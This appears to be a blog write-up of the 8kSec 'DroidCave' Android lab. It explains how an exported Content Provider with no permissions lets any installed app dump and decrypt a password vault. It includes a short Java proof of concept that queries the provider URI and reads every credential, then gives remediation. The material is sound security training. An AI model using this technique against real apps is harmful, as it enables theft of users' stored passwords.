---
title: "DroidCave — 8kSec (Exported Content Provider → password theft)"
published: 2026-08-03
description: "A password manager exposes an exported Content Provider with no read/write permission, so any installed app can query and decrypt the entire vault — zero runtime permissions."
tags: [android, 8ksec, mobile-hacking-lab, content-provider, exported-components, keystore, idor]
category: "mobile"
draft: false
---

> [!NOTE]
> **8kSec Battlegrounds: Android** · *DroidCave — Secure Password Management* · target `com.eightksec.droidcave` · attacker `com.exploit.droidstealer`. A single-tap malicious APK exfiltrates and decrypts the whole vault.
> **Tools:** jadx · Android Studio · ADB.

## 1. Executive summary

DroidCave stores credentials in a local SQLite DB and offers optional AES-256-GCM encryption via the Android Keystore. The fatal flaw: it exposes a **Content Provider with `exported="true"` and no read/write permission**, so any third-party app can query, modify, and **decrypt** the entire password database — without any user-granted permission.

## 2. Target analysis

```xml
<provider android:name="com.eightksec.droidcave.provider.PasswordContentProvider"
          android:exported="true"
          android:authorities="com.eightksec.droidcave.provider"
          android:grantUriPermissions="true"/>
```

| Attribute | Value | Risk |
|---|---|---|
| `exported` | `true` | any app can interact |
| `readPermission` | not set | no access control on reads |
| `writePermission` | not set | no access control on writes |
| `authorities` | fixed, predictable | trivial URI |

The `passwords` table holds `name`, `username`, `password` (BLOB — plaintext or encrypted), `url`, `notes`, `isEncrypted`, timestamps, etc. `allowBackup="true"`, `minSdk=24`, `targetSdk=35`.

## 3. The bug (CWE-284: Improper Access Control)

An exported provider with no permissions is a public API over the vault. Worse, DroidCave's own provider/query path **decrypts** encrypted entries on read (the Keystore key belongs to DroidCave, not the caller), so the attacker gets plaintext back without touching the key.

## 4. Exploitation

The PoC app simply queries the provider and reads every row:

```java
Uri uri = Uri.parse("content://com.eightksec.droidcave.provider/passwords");
Cursor c = getContentResolver().query(uri, null, null, null, null);
while (c.moveToNext()) {
    String name = c.getString(c.getColumnIndex("name"));
    String user = c.getString(c.getColumnIndex("username"));
    String pass = c.getString(c.getColumnIndex("password")); // already decrypted by the provider
    // exfiltrate…
}
```

One button → the full vault, including the "encrypted" entries.

## 5. Fix

Set `exported="false"` (a password vault should never expose a provider), or enforce `signature`-level read/write permissions; never decrypt on behalf of an unauthenticated caller; scope URIs with per-grant `grantUriPermissions` only when truly needed.

## Certificate

![8kSec certificate — DroidCave, Ahmed Alnajjar](/img/certs/8ksec/cert3-1.png)
